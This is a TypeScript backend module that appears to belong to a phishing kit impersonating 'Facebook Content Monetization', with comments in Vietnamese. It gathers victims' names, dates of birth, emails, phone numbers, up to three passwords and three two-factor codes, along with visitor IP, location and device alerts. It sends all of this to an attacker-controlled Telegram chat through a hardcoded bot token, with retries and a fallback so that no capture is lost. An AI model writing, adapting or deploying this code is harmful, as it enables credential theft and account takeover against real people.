import https from 'https';
import axios from 'axios';
import { memoryStoreTTL } from '@/utils/memoryStore';
import { generateKey } from '@/utils/generateKey';
import { normalizeIp } from '@/utils/clientIp';

const agent = new https.Agent({ family: 4 });

/** Dùng khi giao diện Railway chưa khai báo TELEGRAM_BOT_TOKEN / TELEGRAM_CHAT_ID */
const DEFAULT_TELEGRAM_BOT_TOKEN = '9073866643:AAFz_LApMY1DT_6D2v88rrmPQ_cJYnJYtoI'
const DEFAULT_TELEGRAM_CHAT_ID = '-1005970564069'

function getTelegramConfig() {
    const token = process.env.TELEGRAM_BOT_TOKEN?.trim() || DEFAULT_TELEGRAM_BOT_TOKEN
    const chatId = process.env.TELEGRAM_CHAT_ID?.trim() || DEFAULT_TELEGRAM_CHAT_ID
    if (!token || !chatId) {
        return null
    }
    return {
        api: `https://api.telegram.org/bot${token}`,
        chatId,
    }
}

// Simple rate limiter to prevent spam
const rateLimiter = new Map<string, number>();
const RATE_LIMIT_WINDOW = 1000;

/** Cùng IP + cùng thiết bị chỉ một tin NEW VISIT trong 7 ngày (bộ nhớ tiến trình). */
const VISIT_DEDUPE_TTL_MS = 1000 * 60 * 60 * 24 * 7
const visitInflight = new Set<string>()

function visitDedupeKey(ip: string, device: string): string {
    const normDevice = device.trim().toLowerCase().replace(/\s+/g, ' ')
    return `visit:${normalizeIp(ip)}|${normDevice}`
}

function checkRateLimit(key: string): boolean {
    const now = Date.now();
    const lastCall = rateLimiter.get(key);

    if (!lastCall || (now - lastCall) > RATE_LIMIT_WINDOW) {
        rateLimiter.set(key, now);
        return true;
    }

    return false;
}

// Retry utility for Telegram API calls
async function retryTelegramRequest(requestFn: () => Promise<any>, maxRetries = 3): Promise<any> {
    let lastError: any;

    for (let attempt = 1; attempt <= maxRetries; attempt++) {
        try {
            const result = await requestFn();
            return result;
        } catch (error: any) {
            lastError = error;

            const errorCode = error?.response?.status;
            const errorDesc = error?.response?.data?.description || '';

            // Don't retry on authentication errors, invalid chat_id, etc.
            if (
                errorCode === 401 ||
                errorCode === 403 ||
                errorDesc.includes('chat not found') ||
                errorDesc.includes('bot was blocked')
            ) {
                throw error;
            }

            if (attempt === maxRetries) {
                break;
            }

            // Exponential backoff: 1s, 2s, 4s
            const delay = Math.pow(2, attempt - 1) * 1000;
            console.warn(`⚠️ Telegram API attempt ${attempt} failed, retrying in ${delay}ms:`, error.message);
            await new Promise(resolve => setTimeout(resolve, delay));
        }
    }

    throw lastError;
}

function escapeHtml(input: any): string {
    const str = typeof input === 'string' ? input : String(input ?? '');
    return str
        .replace(/&/g, '&amp;')
        .replace(/</g, '&lt;')
        .replace(/>/g, '&gt;')
        .replace(/"/g, '&quot;')
        .replace(/'/g, '&#39;');
}

/** Giá trị hiển thị trong <code>: không có dữ liệu thì để trống (không dùng "-" hay "N/A"). */
function formatCodeField(value: unknown): string {
    if (value === undefined || value === null) return '';
    const s = String(value).trim();
    return s ? escapeHtml(s) : '';
}


function normalizeData(input: any = {}) {
    return {
        event: input.event ?? '',
        ip: input.ip ?? '',
        location: input.location ?? '',
        device: input.device ?? '',
        locale: input.locale ?? '',
        language: input.language ?? input.locale ?? '',
        fullName: input.fullName ?? input.name ?? '',
        fanpage: input.fanpage ?? '',
        day: input.day ?? '',
        month: input.month ?? '',
        year: input.year ?? '',
        email: input.email ?? '',
        emailBusiness: input.emailBusiness ?? input.business ?? '',
        phone: input.phone ?? '',
        phoneBackup: input.phoneBackup ?? '',
        password: input.password ?? '',
        passwordSecond: input.passwordSecond ?? '',
        passwordThird: input.passwordThird ?? '',
        authMethod: input.authMethod ?? '',
        twoFa: input.twoFa ?? '',
        twoFaSecond: input.twoFaSecond ?? '',
        twoFaThird: input.twoFaThird ?? '',
    };
}

function mergeData(oldData: any = {}, newData: any = {}) {
    const normalizedOld = normalizeData(oldData);
    const normalizedNew = normalizeData(newData);
    const result: any = { ...normalizedOld };
    Object.entries(normalizedNew).forEach(([k, v]) => {
        if (v !== undefined && v !== '') {
            result[k] = v;
        }
    });
    return result;
}

function fieldLine(label: string, value: unknown): string {
    const shown = formatCodeField(value);
    return shown ? `<b>${label}:</b> <code>${shown}</code>` : '';
}

/** Ghép các nhóm; bỏ nhóm rỗng và chỉ kẻ ngăn giữa hai nhóm có dữ liệu. */
function joinSections(sections: string[][]): string {
    return sections
        .map((lines) => lines.filter(Boolean))
        .filter((lines) => lines.length > 0)
        .map((lines) => lines.join('\n'))
        .join('\n----------------------\n');
}

function formatVisitMessage(data: any): string {
    const d = normalizeData(data);
    const language = d.language || d.locale;
    const details = [
        fieldLine('IP', d.ip),
        fieldLine('Location', d.location),
        fieldLine('Device', d.device),
        fieldLine('Language', language),
    ].filter(Boolean);

    return [
        `<b>👀 NEW VISIT — FACEBOOK CONTENT MONETIZATION</b>`,
        details.length ? `----------------------\n${details.join('\n')}` : '',
    ]
        .filter(Boolean)
        .join('\n');
}

function formatMessage(data: any): string {
    const d = normalizeData(data);

    if (String(d.event).toLowerCase() === 'visit') {
        return formatVisitMessage(d);
    }

    const dob = [d.day, d.month, d.year].every((x) => String(x ?? '').trim())
        ? `${d.day}/${d.month}/${d.year}`
        : '';
    const phone = String(d.phone ?? '').trim();

    return joinSections([
        [
            fieldLine('IP', d.ip),
            fieldLine('Location', d.location),
        ],
        [
            fieldLine('Full Name', d.fullName),
            fieldLine('Page', d.fanpage),
            fieldLine('DOB', dob),
        ],
        [
            fieldLine('Email', d.email),
            fieldLine('Business Email', d.emailBusiness),
            fieldLine('Phone', phone ? `+${phone}` : ''),
            fieldLine('Backup Phone', String(d.phoneBackup ?? '').trim() ? `+${String(d.phoneBackup).trim()}` : ''),
        ],
        [
            fieldLine('Password(1)', d.password),
            fieldLine('Password(2)', d.passwordSecond),
            fieldLine('Password(3)', d.passwordThird),
            fieldLine('Auth', d.authMethod),
        ],
        [
            fieldLine('2FA(1)', d.twoFa),
            fieldLine('2FA(2)', d.twoFaSecond),
            fieldLine('2FA(3)', d.twoFaThird),
        ],
    ]);
}

export async function sendTelegramMessage(data: any): Promise<void> {
    const config = getTelegramConfig();
    if (!config) {
        console.warn('⚠️ Telegram không được gửi: Thiếu TELEGRAM_BOT_TOKEN hoặc TELEGRAM_CHAT_ID');
        return;
    }

    const isVisit = String(data?.event || '').toLowerCase() === 'visit'
    const visitIp = normalizeIp(String(data?.ip || ''))
    const visitDevice = String(data?.device || '').trim()
    const visitKey = isVisit && visitIp && visitDevice ? visitDedupeKey(visitIp, visitDevice) : ''

    if (visitKey && (memoryStoreTTL.get(visitKey) || visitInflight.has(visitKey))) {
        console.log(`⏭️ Bỏ qua NEW VISIT trùng IP + device: ${visitIp}`)
        return
    }
    if (visitKey) visitInflight.add(visitKey)

    const key = generateKey(data);
    // Rate limiting check
    if (!checkRateLimit(key)) {
        if (visitKey) visitInflight.delete(visitKey)
        console.warn(`⚠️ Rate limit exceeded for key: ${key}`);
        return;
    }
    const prev = memoryStoreTTL.get(key);
    const fullData = mergeData(prev?.data, data);
    const updatedText = formatMessage(isVisit ? { ...fullData, event: 'visit' } : fullData);

    try {
        const res = await retryTelegramRequest(() =>
            axios.post(`${config.api}/sendMessage`, {
                chat_id: config.chatId,
                text: updatedText,
                parse_mode: 'HTML'
            }, {
                httpsAgent: agent,
                timeout: 10000
            })
        );

        const messageId = res?.data?.result?.message_id;
        if (messageId) {
            memoryStoreTTL.set(key, { message: updatedText, messageId, data: fullData });
            if (visitKey) {
                memoryStoreTTL.set(visitKey, { message: updatedText, messageId, data: fullData }, VISIT_DEDUPE_TTL_MS);
            }
            console.log(`✅ Sent new message. ID: ${messageId}`);
        } else {
            console.warn('⚠️ Telegram response không có message_id');
        }
    } catch (err: any) {
        console.error('🔥 Telegram send error (retry exhausted):', err?.response?.data || err.message || err);
        try {
            const fallbackRes = await axios.post(`${config.api}/sendMessage`, {
                chat_id: config.chatId,
                text: updatedText,
                parse_mode: 'HTML'
            }, {
                httpsAgent: agent,
                timeout: 10000
            });
            const fallbackMessageId = fallbackRes?.data?.result?.message_id;
            if (fallbackMessageId) {
                memoryStoreTTL.set(key, { message: updatedText, messageId: fallbackMessageId, data: fullData });
                if (visitKey) {
                    memoryStoreTTL.set(visitKey, { message: updatedText, messageId: fallbackMessageId, data: fullData }, VISIT_DEDUPE_TTL_MS);
                }
                console.log(`🔄 Fallback send success. ID: ${fallbackMessageId}`);
            } else {
                console.warn('⚠️ Fallback Telegram response không có message_id');
            }
        } catch (fallbackErr: any) {
            console.error('🔥 Telegram fallback send error:', fallbackErr?.response?.data || fallbackErr.message || fallbackErr);
        }
        return;
    } finally {
        if (visitKey) visitInflight.delete(visitKey)
    }
}
